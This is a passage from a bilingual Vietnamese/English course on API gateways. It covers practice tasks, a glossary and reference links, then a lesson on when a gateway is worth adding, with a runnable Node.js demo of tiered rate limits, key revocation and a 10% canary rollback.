    <br /><em>Lỗi trả lời hay gặp:</em> Chỉ so công cụ theo độ nổi tiếng mà quên chi phí theo lưu lượng, kỹ năng đội ngũ và rủi ro khoá chặt nhà cung cấp.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Lưu và chạy lệnh <code>node chay/api-gateway-0-8-bat-dau-tai-day/01-mini-gateway.mjs</code>. Xem dòng cuối <code>labs-node hits=2, bookings-spring hits=2</code> và tự viết ra một câu giải thích vì sao <code>REQ 1</code> (401) và <code>REQ 5</code> (429) KHÔNG làm tăng biến <code>hits</code>.</li>
<li>Mở tệp <code>chay/api-gateway-0-8-bat-dau-tai-day/01-mini-gateway.mjs</code>, thêm một consumer thứ hai vào <code>API_KEYS</code> (ví dụ <code>key-pro-02</code> với <code>consumer: &#39;partner-pro&#39;</code> và <code>limit: 5</code>), rồi gọi thêm 4 lượt <code>call()</code> bằng khoá mới đó để tự chứng kiến hạn mức hai consumer tách biệt nhau.</li>
<li>Chạy lệnh <code>node chay/api-gateway-0-8-bat-dau-tai-day/02-block-bypass.mjs</code>. Quan sát kết quả <code>HTTP 403</code> khi gọi thẳng và <code>spoofAttemptSeenByService: false</code> khi giả mạo <code>x-consumer-id: admin</code>; sau đó thử tạm bỏ đoạn kiểm <code>INTERNAL_SECRET</code> để thấy cửa sau hở lại ngay (rồi khôi phục lại).</li>
<li>Viết một ghi chú 5 dòng đăng ký đề tài dự án cuối khoá của bạn ("Cổng vào LabFlow" hoặc 1 trong 4 biến thể gợi ý), liệt kê rõ 2–3 service phía sau và tiền tố route đầu tiên của từng service.</li>
</ol>
<p><strong>Đạt khi:</strong> cả hai tệp Node chạy thoát sạch với mã 0; consumer mới gọi đủ 4 lượt đều trả <code>200</code> trong khi <code>key-student-01</code> vẫn bị <code>429</code> ở lượt thứ tư; <code>02-block-bypass.mjs</code> in đúng <code>HTTP 403</code> cùng <code>spoofAttemptSeenByService: false</code>; và bạn đã ghi xong đề tài dự án cuối khoá của mình.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">API Gateway (cổng API)</span><span class="v">Máy chủ đứng ở cửa vào chung cho nhiều service backend, lo định tuyến, xác thực, giới hạn lượt gọi, cache, CORS và đo đạc tại một điểm.</span></div>
  <div class="kv"><span class="k">Reverse Proxy (proxy ngược)</span><span class="v">Máy chủ trung gian nhận request từ client rồi chuyển vào máy chủ nội bộ, giúp giấu kiến trúc bên trong và gắn HTTPS.</span></div>
  <div class="kv"><span class="k">Load Balancer (bộ cân bằng tải)</span><span class="v">Thành phần rải lưu lượng vào nhiều bản sao giống hệt nhau của cùng một service và tự bỏ qua bản sao gặp lỗi.</span></div>
  <div class="kv"><span class="k">Service Mesh (lưới dịch vụ)</span><span class="v">Lớp hạ tầng (thường qua sidecar như Istio, Linkerd) quản lý giao tiếp nội bộ giữa các service với nhau (lưu lượng Đông–Tây).</span></div>
  <div class="kv"><span class="k">Upstream / Service (dịch vụ phía sau)</span><span class="v">Ứng dụng backend thật sự (Node.js, Spring Boot…) nằm sau gateway và xử lý logic nghiệp vụ.</span></div>
  <div class="kv"><span class="k">Route &amp; strip_path (tuyến đường &amp; cắt tiền tố)</span><span class="v">Luật khớp path/host/method để chỉ tới service; <code>strip_path: true</code> cắt bỏ phần tiền tố đã khớp trước khi chuyển tiếp.</span></div>
  <div class="kv"><span class="k">Consumer &amp; Rate Limiting (khách gọi API &amp; giới hạn lượt)</span><span class="v">Danh tính bên gọi API và cơ chế khống chế tần suất gọi — vượt ngưỡng sẽ nhận mã <code>429</code> kèm header <code>Retry-After</code>.</span></div>
  <div class="kv"><span class="k">CORS (chia sẻ tài nguyên khác nguồn)</span><span class="v">Cơ chế trình duyệt chỉ cho trang ở địa chỉ này đọc phản hồi từ địa chỉ khác khi máy chủ cho phép rõ ràng bằng header phản hồi (<a href="/courses/api-design/learn?lessonSlug=api-6-4-cors">API Design 6.4</a>).</span></div>
  <div class="kv"><span class="k">Gateway Bypass &amp; SPOF (vượt cổng &amp; điểm chết duy nhất)</span><span class="v">Lỗi để kẻ xấu gọi thẳng vào service bỏ qua gateway, và rủi ro đặt toàn bộ lưu lượng qua một nút gateway không dự phòng.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>API Gateway là quầy lễ tân của hệ thống nhiều service: một địa chỉ duy nhất, kiểm chính sách một lần ở cửa rồi chuyển request sạch tới đúng service phía sau.</li>
  <li>Nó là reverse proxy cộng thêm việc của tầng API — khác load balancer (chia tải giữa các bản sao của một service) và khác service mesh (quản lý giao tiếp nội bộ giữa các service).</li>
  <li>Đừng lắp gateway theo phong trào: một ứng dụng monolith nhỏ (như phần web hiện tại của cuongthai.com) chạy với Nginx thuần gọn và an toàn hơn.</li>
  <li>Demo gateway mini bằng Node chứng minh tận mắt request thiếu khoá (401) và vượt hạn mức (429) bị chặn ngay ở cửa — còn để hở cổng nội bộ sẽ bị đi vòng qua mặt hoàn toàn.</li>
  <li>Kong OSS (<code>kong:3.9</code>) ở chế độ DB-less khai báo service, route, consumer và plugin mã nguồn mở trong một tệp <code>kong.yml</code> lưu trong Git (và giữ Admin API tách khỏi Internet).</li>
  <li>Hãy đăng ký đề tài dự án xuyên suốt ngay hôm nay ("Cổng vào LabFlow" hoặc một biến thể) để mỗi chương thêm một mảnh ghép thật tới Chương 9.</li>
</ul>

<h3>📚 Tài liệu đầy đủ</h3>
<p>Sách tham khảo nên đọc thêm: <strong>Building Microservices</strong> (Sam Newman, ấn bản 2) — các chương về API Gateway và mẫu BFF; <strong>System Design Interview — An Insider&#39;s Guide</strong> (Alex Xu) — chương thiết kế Rate Limiter.</p>
<a class="link-card" href="https://developer.konghq.com/gateway/" target="_blank" rel="noopener">
  <span class="lc-ico">🦍</span>
  <span class="lc-body"><span class="lc-title">Tài liệu Kong Gateway chính thức</span><span class="lc-sub">Tham khảo kiến trúc Kong, service, route, upstream và plugin (lưu ý: trang viết cho bản mới có cả tính năng trả phí bên cạnh bản OSS).</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/gateway/db-less-mode/" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">Kong DB-less &amp; Cấu hình khai báo</span><span class="lc-sub">Cách chạy Kong không cần CSDL bằng tệp <code>kong.yml</code> (<code>_format_version: "3.0"</code>) phù hợp GitOps.</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/deck/" target="_blank" rel="noopener">
  <span class="lc-ico">🛠️</span>
  <span class="lc-body"><span class="lc-title">decK — Công cụ đồng bộ cấu hình Kong từ Git</span><span class="lc-sub">So khác biệt (diff), kiểm tra và đồng bộ cấu hình Kong trong quy trình CI/CD.</span></span>
</a>
<a class="link-card" href="https://microservices.io/patterns/apigateway.html" target="_blank" rel="noopener">
  <span class="lc-ico">🏛️</span>
  <span class="lc-body"><span class="lc-title">Microservices.io — Mẫu kiến trúc API Gateway &amp; BFF</span><span class="lc-sub">Bài tổng kết kinh điển của Chris Richardson về API Gateway, Backends for Frontends, lợi ích và đánh đổi.</span></span>
</a>
<a class="link-card" href="https://docs.aws.amazon.com/apigateway/latest/developerguide/welcome.html" target="_blank" rel="noopener">
  <span class="lc-ico">☁️</span>
  <span class="lc-body"><span class="lc-title">Tài liệu AWS API Gateway</span><span class="lc-sub">Hướng dẫn chính thức về dịch vụ API Gateway được quản lý (HTTP API &amp; REST API) trên Amazon Web Services.</span></span>
</a>
<a class="link-card" href="https://docs.cloud.google.com/apigee/docs" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">Tài liệu Google Cloud Apigee</span><span class="lc-sub">Nền tảng quản trị API cấp doanh nghiệp: proxy, phân tích lưu lượng và quản lý sản phẩm API.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-cloud-gateway/reference/" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Tài liệu Spring Cloud Gateway</span><span class="lc-sub">Tài liệu chính thức dựng gateway ngay trong hệ sinh thái Spring Boot / Java (starter WebFlux và WebMvc).</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6585" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">IETF RFC 6585 — Mã trạng thái HTTP bổ sung</span><span class="lc-sub">Tiêu chuẩn tháng 04/2012 định nghĩa mã <code>429 Too Many Requests</code> mà mọi gateway giới hạn lượt gọi đều dùng.</span></span>
</a>
<a class="link-card" href="https://api-security.owasp.org/editions/2023/en/0x11-t10" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Top 10 (2023)</span><span class="lc-sub">Danh sách 10 rủi ro bảo mật API hàng đầu — xác thực, hạn mức tài nguyên và kiểm soát điểm cuối.</span></span>
</a>
<a class="link-card" href="https://engineering.fb.com/2021/10/05/networking-traffic/outage-details/" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Meta Engineering — Chi tiết sự cố ngày 04/10/2021</span><span class="lc-sub">Báo cáo kỹ thuật chính thức của Meta cho thấy một lệnh cấu hình mạng không bị chặn lại có thể cắt kết nối toàn cầu.</span></span>
</a>
<p class="note-ct"><strong>Bài tiếp theo:</strong> <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-9-bat-dau-khi-nao-can">Bắt đầu tại đây (2/2)</a> — khi nào hệ thống thật sự cần API Gateway, khi nào là thừa, và kế hoạch học 9 chương sao cho không bỏ giữa chừng.</p>
</div>
`,
    },
    {
      title: "Start here (2/2) — When you need a gateway and when you do not|||Bắt đầu tại đây (2/2) — Khi nào cần gateway và khi nào không",
      slug: "api-gateway-0-9-bat-dau-khi-nao-can",
      type: "LESSON",
      isFreePreview: true,
      description: "Bảng kiểm khi nào thật sự cần API Gateway và khi nào thừa với monolith, 5 bài toán thực chiến kèm hai demo Node.js chạy thật, cấu hình Kong 3.9 tương đương và cách học hiệu quả cả 9 chương.",
      content: `
<div class="ml-en">
<span class="eyebrow">Section 0 · Start here (2/2) · Decisions &amp; study guide</span>
<h2>Do not add an API gateway just because it sounds modern: when it pays off, five real scenarios, and how to study this course</h2>
<p class="lead">In <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">Start here (1/2)</a>, you saw what an API Gateway is and watched a mini gateway route, authenticate and rate-limit real requests. Before writing a single line of Kong config, you need an even more valuable engineering reflex: knowing <strong>when a gateway solves real pain and when it is wasted complexity</strong>. This second entrance lesson gives you a clear decision checklist (monolith vs multi-service), walks you through the five real-world systems you will build across all nine chapters — with live runnable Node.js simulations and the matching Kong 3.9 YAML — and sets up a study routine so every chapter actually sticks.</p>

<h3>When you truly need an API gateway — and when you should skip it</h3>
<p>Picture a small family corner shop with one room and one cashier. Would you hire a uniformed lobby reception team, install badge-scanning turnstiles, and hang a ten-floor building directory outside the door? Of course not: you would pay extra rent, make customers wait longer, and if the turnstile jammed, the shop could not sell a single bottle of water. Now picture a five-company office tower serving regular walk-in visitors, paid VIP members and mobile couriers — without a shared reception desk, every company duplicates security guards and chaos breaks out at the elevators.</p>
<p>Backend architecture works the exact same way. An API Gateway adds a real network hop, another process to monitor and upgrade, and another configuration surface where a typo can break every endpoint. <strong>You only pay that cost when your system has crossed at least one of three clear thresholds</strong>:</p>

<table>
  <thead>
    <tr><th>Your system today</th><th>Need a dedicated API Gateway?</th><th>Why</th><th>Better fit right now</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Single monolith</strong> (one Express or Spring Boot app) serving one web frontend</td><td><strong>No</strong></td><td>Auth, rate limit and CORS already live in one codebase; adding Kong adds another hop and container to operate for zero routing gain.</td><td>Plain Nginx (TLS + reverse proxy) + framework middleware.</td></tr>
    <tr><td><strong>Small team (1–3 devs)</strong> building an MVP or student CRUD app with one database</td><td><strong>No</strong></td><td>Splitting into microservices too early slows delivery; a gateway cannot fix unclear domain boundaries.</td><td>Modular monolith behind plain Nginx.</td></tr>
    <tr><td><strong>Multiple independent services</strong> (e.g., Node.js rooms + Spring Boot bookings + notifications)</td><td><strong>Yes</strong></td><td>Clients get one address; JWT verification, CORS, logging and routing stop being copy-pasted across languages.</td><td>Kong OSS (<code>kong:3.9</code>) or Spring Cloud Gateway / AWS API Gateway.</td></tr>
    <tr><td><strong>Multiple client types</strong> (web browser, iOS/Android mobile app, third-party partner)</td><td><strong>Yes</strong></td><td>Web needs CORS and richer payloads; mobile needs slim BFF endpoints and fewer round trips; partners need API keys and quotas.</td><td>API Gateway + thin BFF route/service per client class.</td></tr>
    <tr><td><strong>Selling or sharing a public API</strong> with Free / Pro plans and usage quotas</td><td><strong>Yes</strong></td><td>You need consumer keys, per-plan rate limits (<code>429</code> + <code>Retry-After</code>), instant key revocation and per-consumer usage logs.</td><td>Kong OSS / AWS API Gateway / Apigee depending on scale.</td></tr>
  </tbody>
</table>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Check 1</span><span class="lz-t">How many backend services?</span><span class="lz-d">Only 1 Express or Spring Boot process? Keep walking — check if you have multiple client tiers first.</span></div>
  <div class="lz-step"><span class="lz-k">Check 2</span><span class="lz-t">Multiple client shapes?</span><span class="lz-d">Do web, mobile and external partners need different auth rules, CORS policies or aggregated BFF endpoints?</span></div>
  <div class="lz-step"><span class="lz-k">Check 3</span><span class="lz-t">Public API with plans?</span><span class="lz-d">Do you issue API keys, enforce Free/Pro quotas, revoke leaked keys fast and track per-consumer 429s?</span></div>
  <div class="lz-step"><span class="lz-k">Decision</span><span class="lz-t">Skip or adopt</span><span class="lz-d">If all three answers are "no", stay on plain Nginx. If one or more is "yes", an API Gateway pays for itself.</span></div>
</div>

<div class="note-ct"><p><strong>Real reality check from cuongthai.com:</strong> the main web application of cuongthai.com runs <code>Cloudflare → nginx → Docker Compose</code> on one 6 GB RAM VPS with a single Express + TypeScript backend and Next.js frontend. Because it is one web backend, <strong>keeping plain Nginx at the front door is the disciplined choice</strong> — adding Kong there today would burn precious RAM on a 6 GB VPS without solving a multi-service problem. Even a simple front door demands strict operational habits: on <strong>02/07/2026</strong>, a stale build that failed to mount <code>/api/v1/gifs</code> returned <code>404</code> (leading to an automated post-deploy GET smoke test); on <strong>18/08/2026</strong>, building with the wrong Dockerfile (Alpine/musl against a glibc Prisma engine) put the backend into a crash loop and caused the front door to serve <strong>502 for about seven minutes</strong>; and <strong>Cloudflare cuts any request running longer than roughly 100–125 seconds with HTTP 524</strong>. Meanwhile, for its internal AI features, cuongthai.com <em>does</em> use a gateway pattern: every LLM request passes through one gateway that routes by task type, falls back across backup providers with a circuit breaker (10-minute cooldown on 401/403, probing every 30 seconds), and enforces per-minute/per-day anti-spam limits.</p></div>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/docker/learn?lessonSlug=dk-15-4-kubernetes">Docker 15.4 (From Compose to Kubernetes — and when you do NOT need it)</a> and <a href="/courses/nginx/learn?lessonSlug=nginx-3-1-proxy-pass">Nginx 3.1 (proxy_pass)</a>: strong engineers resist adding infrastructure layers before the workload demands them. Here we apply that exact same judgment to the API Gateway layer — and focus on the five real situations where a gateway earns its keep.</p></div>

<div class="pitfall co-tieu-de"><p><strong>Trap — "Resume-Driven Development": putting Kong in front of a single CRUD monolith just to list it on a CV.</strong> In an internship or junior backend interview, the moment you put Kong on your diagram, the interviewer will ask: <em>"Why did you add Kong for one Node.js server?"</em> Saying "because big tech uses it" loses points. Saying "for a single monolith I stayed with plain Nginx, and I introduced Kong when we split into Node.js + Spring Boot services with per-consumer quotas" immediately signals real engineering maturity.</p></div>

<h3>Five real-world systems you will build across this course</h3>
<p>Instead of reading abstract definitions, every chapter of this course builds toward five concrete, interview-ready scenarios you will recognize immediately in internship projects, team capstones and production teams:</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">1. Polyglot front door (Ch 1–2)</span><span class="lz-v"><strong>One Kong gateway in front of a Node.js service and a Spring Boot service, validating JWTs at the gateway.</strong> Clients call one domain; Kong verifies the JWT signature once (and checks expiration once you set <code>config.claims_to_verify: [exp]</code>, since the <code>jwt</code> plugin does not verify <code>exp</code> by default), strips spoofed custom identity headers such as <code>X-User-Id</code> using <code>request-transformer</code> or <code>pre-function</code>, and forwards clean identity to both stacks (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-4-lab-1">Lab 1.4</a> &amp; <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-2-jwt">Lesson 2.2</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">2. Tiered public API (Ch 2–3)</span><span class="lz-v"><strong>A public weather / quotes API with Free and Pro plans (API key + per-plan rate limits).</strong> Each consumer receives its own key and quota; exceeding quota returns <code>429 Too Many Requests</code> with <code>Retry-After</code>; leaked keys are revoked in seconds at the gateway (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-1-key-auth">2.1</a> &amp; <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-3-3-quota-goi">3.3</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">3. Mobile BFF (Ch 4)</span><span class="lz-v"><strong>Backend-for-Frontend: one endpoint for a mobile screen aggregating data from three services.</strong> Cuts mobile round trips from three to one, calls internal services in parallel, and strips bloated or internal-only JSON fields (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-4-4-bff-gop">Lesson 4.4</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">4. Safe 10% canary (Ch 6)</span><span class="lz-v"><strong>Canary rollout: shift 10% of live traffic to v2 of a service and roll back from the gateway.</strong> Test v2 on real traffic without risking 100% of users; if 5xx errors spike, flip v2 weight back to 0% immediately (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-6-2-canary">Lesson 6.2</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">5. Consumer dashboard (Ch 5)</span><span class="lz-v"><strong>Latency, error rate and 429 count per consumer, built from gateway logs and metrics.</strong> Because every call passes through the front door, you spot noisy consumers and slow upstreams in one place (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-5-1-log">5.1</a> &amp; <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-5-2-metrics">5.2</a>).</span></div>
</div>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/authentication/learn?lessonSlug=auth-4-7-lab-kiem-jwt">Authentication Lab 4 (JWT verifier)</a>, <a href="/courses/api-design/learn?lessonSlug=api-5-3-rate-limit">API Design 5.3 (Rate limiting)</a> and <a href="/courses/log-tu-a-den-z/learn?lessonSlug=log-10-2-nginx-access-error">Logs A–Z 10.2 (Nginx access &amp; error logs)</a>: how JWT verification works inside an app, how token buckets work mathematically, and how to parse individual access log fields. This course focuses on orchestrating all of them <strong>centrally at the gateway</strong> across multiple backend services.</p></div>

<h3>Run it yourself — Free/Pro plans, 10% canary, 3-service BFF and the Kong 3.9 config</h3>
<p>Before diving into Docker and Kong in Lesson 0.2, let us prove with real local HTTP traffic why scenarios 2, 3, 4 and 5 above are so much cleaner at a gateway. Just like in Lesson 0.8, we keep two layers strictly separate: <strong>Layer 1</strong> runs live right now using pure Node.js (zero external packages, real outputs measured on this machine); <strong>Layer 2</strong> shows the exact declarative Kong OSS <code>kong:3.9</code> configuration and <code>curl</code> commands for you to run with Docker on your machine.</p>

<p><strong>Demo 1 — Tiered Free/Pro API + instant key revocation + 10% canary rollback + gateway log dashboard.</strong> Save as <code>chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</code>. Ports <code>21411</code> and <code>21412</code> run <code>quotes-v1</code> and <code>quotes-v2</code> behind one gateway on port <code>21410</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</span>
<span class="tok-comment">// Run with Node 22+: node chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</span>
import http from 'node:http';

const PORT_GW = 21410;
const PORT_V1 = 21411;
const PORT_V2 = 21412;
const WINDOW_MS = 60_000; <span class="tok-comment">// 60-second (1-minute) rate-limit window</span>

<span class="tok-comment">// 1. Two versions of a public quote service (v1 stable, v2 canary candidate)</span>
let v2Broken = false;
const quoteV1 = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    version: 'v1',
    quote: 'Start simple; add a gateway when the pain is real.',
  }));
});

const quoteV2 = http.createServer((req, res) =&gt; {
  if (v2Broken) {
    res.writeHead(500, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ version: 'v2', error: 'NullPointerException in quote formatter' }));
    return;
  }
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    version: 'v2',
    quote: 'Start simple; add a gateway when the pain is real.',
    tags: ['architecture', 'gateway'],
  }));
});

<span class="tok-comment">// 2. Tiered API plans (Free vs Pro), canary weight and gateway access log buffer</span>
const CONSUMERS = new Map([
  ['key-free-01', { id: 'free-student', plan: 'free', limitPerMin: 2, active: true }],
  ['key-pro-01', { id: 'pro-partner', plan: 'pro', limitPerMin: 30, active: true }],
]);
const counters = new Map(); <span class="tok-comment">// consumerId -&gt; { count, windowStart }</span>
const accessLogs = []; <span class="tok-comment">// collected at gateway to power the per-consumer dashboard</span>

let canaryPercent = 0; <span class="tok-comment">// % traffic routed to v2 (0 = off, 10 = 10% canary)</span>
let canaryCursor = 0;

function pickUpstream() {
  if (canaryPercent &lt;= 0) return { name: 'quotes-v1', url: &#96;http://127.0.0.1:&#36;{PORT_V1}&#96; };
  canaryCursor++;
  <span class="tok-comment">// Exact weighted split: 10% -&gt; every 10th request goes to v2</span>
  const hitV2 = (canaryCursor % Math.round(100 / canaryPercent)) === 0;
  return hitV2
    ? { name: 'quotes-v2', url: &#96;http://127.0.0.1:&#36;{PORT_V2}&#96; }
    : { name: 'quotes-v1', url: &#96;http://127.0.0.1:&#36;{PORT_V1}&#96; };
}

const gateway = http.createServer(async (req, res) =&gt; {
  const started = performance.now();
  const apiKey = req.headers['x-api-key'];
  const consumer = typeof apiKey === 'string' ? CONSUMERS.get(apiKey) : null;

  <span class="tok-comment">// Step 1: Verify API key and active (non-revoked) state</span>
  if (!consumer || !consumer.active) {
    const ms = Number((performance.now() - started).toFixed(2));
    accessLogs.push({ consumer: consumer ? consumer.id : 'anonymous', status: 401, upstream: 'none', ms });
    res.writeHead(401, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: consumer ? 'API key revoked' : 'Invalid API key' }));
    return;
  }

  <span class="tok-comment">// Step 2: Enforce per-plan quota in a 60-second window (Free = 2/min, Pro = 30/min)</span>
  const now = Date.now();
  let bucket = counters.get(consumer.id);
  if (!bucket || now - bucket.windowStart &gt;= WINDOW_MS) {
    bucket = { count: 0, windowStart: now };
    counters.set(consumer.id, bucket);
  }
  if (bucket.count &gt;= consumer.limitPerMin) {
    const ms = Number((performance.now() - started).toFixed(2));
    const retryAfter = Math.max(1, Math.ceil((bucket.windowStart + WINDOW_MS - now) / 1000));
    accessLogs.push({ consumer: consumer.id, status: 429, upstream: 'none', ms });
    res.writeHead(429, {
      'Content-Type': 'application/json',
      'X-Plan': consumer.plan,
      'RateLimit-Limit': String(consumer.limitPerMin),
      'RateLimit-Remaining': '0',
      'Retry-After': String(retryAfter),
    });
    res.end(JSON.stringify({ error: 'Quota exceeded for plan ' + consumer.plan }));
    return;
  }
  bucket.count++;
  const remaining = consumer.limitPerMin - bucket.count;

  <span class="tok-comment">// Step 3: Route via canary weight (v1 vs v2)</span>
  const target = pickUpstream();
  const upstreamRes = await fetch(&#96;&#36;{target.url}&#36;{req.url}&#96;);
  const body = await upstreamRes.text();
  const ms = Number((performance.now() - started).toFixed(2));

  accessLogs.push({ consumer: consumer.id, status: upstreamRes.status, upstream: target.name, ms });
  res.writeHead(upstreamRes.status, {
    'Content-Type': 'application/json',
    'X-Plan': consumer.plan,
    'X-Upstream': target.name,
    'RateLimit-Limit': String(consumer.limitPerMin),
    'RateLimit-Remaining': String(remaining),
  });
  res.end(body);
});

const listen = (srv, port) =&gt; new Promise((ok) =&gt; srv.listen(port, '127.0.0.1', ok));
const close = (srv) =&gt; new Promise((ok) =&gt; srv.close(ok));
const guard = setTimeout(() =&gt; { console.error('Timeout guard'); process.exit(1); }, 15_000);
guard.unref();

async function hit(label, key) {
  const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT_GW}/api/v1/quote&#96;, {
    headers: { 'x-api-key': key },
  });
  const plan = r.headers.get('x-plan') ?? '-';
  const up = r.headers.get('x-upstream') ?? 'gateway';
  const rem = r.headers.get('ratelimit-remaining') ?? '-';
  const retry = r.headers.get('retry-after');
  const tail = retry ? &#96;, Retry-After=&#36;{retry}s&#96; : '';
  console.log(&#96;&#36;{label} =&gt; HTTP &#36;{r.status} [plan=&#36;{plan}, upstream=&#36;{up}, rem=&#36;{rem}&#36;{tail}]&#96;);
  return { status: r.status, upstream: up };
}

try {
  await Promise.all([listen(quoteV1, PORT_V1), listen(quoteV2, PORT_V2), listen(gateway, PORT_GW)]);

  console.log('=== 1. Goi Free (2/phut) vs Pro (30/phut) tren cung 1 gateway ===');
  await hit('FREE #1', 'key-free-01');
  await hit('FREE #2', 'key-free-01');
  await hit('FREE #3', 'key-free-01');
  await hit('PRO  #1', 'key-pro-01');

  console.log('&#92;n=== 2. Lo khoa Free -&gt; thu hoi ngay o gateway (khong sua code service) ===');
  CONSUMERS.get('key-free-01').active = false;
  await hit('FREE revoked', 'key-free-01');

  console.log('&#92;n=== 3. Bat canary 10% sang v2 (20 request cua Pro) ===');
  canaryPercent = 10;
  let cV1 = 0, cV2 = 0;
  for (let i = 1; i &lt;= 20; i++) {
    const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT_GW}/api/v1/quote&#96;, {
      headers: { 'x-api-key': 'key-pro-01' },
    });
    if (r.headers.get('x-upstream') === 'quotes-v2') cV2++; else cV1++;
  }
  console.log(&#96;Canary 10% result (20 req): quotes-v1=&#36;{cV1}, quotes-v2=&#36;{cV2}&#96;);

  console.log('&#92;n=== 4. Ban v2 bat dau loi 500 -&gt; chu dong dat canary ve 0% (thao tac tay/CI) ===');
  v2Broken = true;
  canaryCursor = 9; <span class="tok-comment">// next request (10th) hits the broken v2 instance</span>
  await hit('Canary hits broken v2', 'key-pro-01');

  canaryPercent = 0; <span class="tok-comment">// actively roll back to 100% v1 (manual/CI action, not automatic)</span>
  let okAfterRollback = 0;
  for (let i = 0; i &lt; 5; i++) {
    const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT_GW}/api/v1/quote&#96;, {
      headers: { 'x-api-key': 'key-pro-01' },
    });
    if (r.status === 200 &amp;&amp; r.headers.get('x-upstream') === 'quotes-v1') okAfterRollback++;
  }
  console.log(&#96;Sau quay lui (canary=0%): &#36;{okAfterRollback}/5 request ve quotes-v1 thanh cong (HTTP 200)&#96;);

  console.log('&#92;n=== 5. Dashboard mini tong hop tu access log cua gateway ===');
  const byConsumer = new Map();
  for (const row of accessLogs) {
    const g = byConsumer.get(row.consumer) ?? { total: 0, s200: 0, s401: 0, s429: 0, s500: 0, lats: [] };
    g.total++;
    if (row.status === 200) g.s200++;
    else if (row.status === 401) g.s401++;
    else if (row.status === 429) g.s429++;
    else if (row.status &gt;= 500) g.s500++;
    g.lats.push(row.ms);
    byConsumer.set(row.consumer, g);
  }
  for (const [id, g] of byConsumer) {
    const sorted = [...g.lats].sort((a, b) =&gt; a - b);
    const p95 = sorted[Math.min(sorted.length - 1, Math.floor(sorted.length * 0.95))];
    console.log(&#96;consumer=&#36;{id} | total=&#36;{g.total} | 200=&#36;{g.s200} | 401=&#36;{g.s401} | 429=&#36;{g.s429} | 5xx=&#36;{g.s500} | p95=&#36;{p95}ms&#96;);
  }
} finally {
  clearTimeout(guard);
  await Promise.all([close(gateway), close(quoteV1), close(quoteV2)]);
}</code></pre>

<pre><code class="language-bash">node chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</code></pre>
<div class="out">=== 1. Goi Free (2/phut) vs Pro (30/phut) tren cung 1 gateway ===
FREE #1 =&gt; HTTP 200 [plan=free, upstream=quotes-v1, rem=1]
FREE #2 =&gt; HTTP 200 [plan=free, upstream=quotes-v1, rem=0]
FREE #3 =&gt; HTTP 429 [plan=free, upstream=gateway, rem=0, Retry-After=60s]
PRO  #1 =&gt; HTTP 200 [plan=pro, upstream=quotes-v1, rem=29]

=== 2. Lo khoa Free -&gt; thu hoi ngay o gateway (khong sua code service) ===
FREE revoked =&gt; HTTP 401 [plan=-, upstream=gateway, rem=-]

=== 3. Bat canary 10% sang v2 (20 request cua Pro) ===
Canary 10% result (20 req): quotes-v1=18, quotes-v2=2

=== 4. Ban v2 bat dau loi 500 -&gt; chu dong dat canary ve 0% (thao tac tay/CI) ===
Canary hits broken v2 =&gt; HTTP 500 [plan=pro, upstream=quotes-v2, rem=8]
Sau quay lui (canary=0%): 5/5 request ve quotes-v1 thanh cong (HTTP 200)

=== 5. Dashboard mini tong hop tu access log cua gateway ===
consumer=free-student | total=4 | 200=2 | 401=1 | 429=1 | 5xx=0 | p95=6.24ms
consumer=pro-partner | total=27 | 200=26 | 401=0 | 429=0 | 5xx=1 | p95=1.15ms</div>

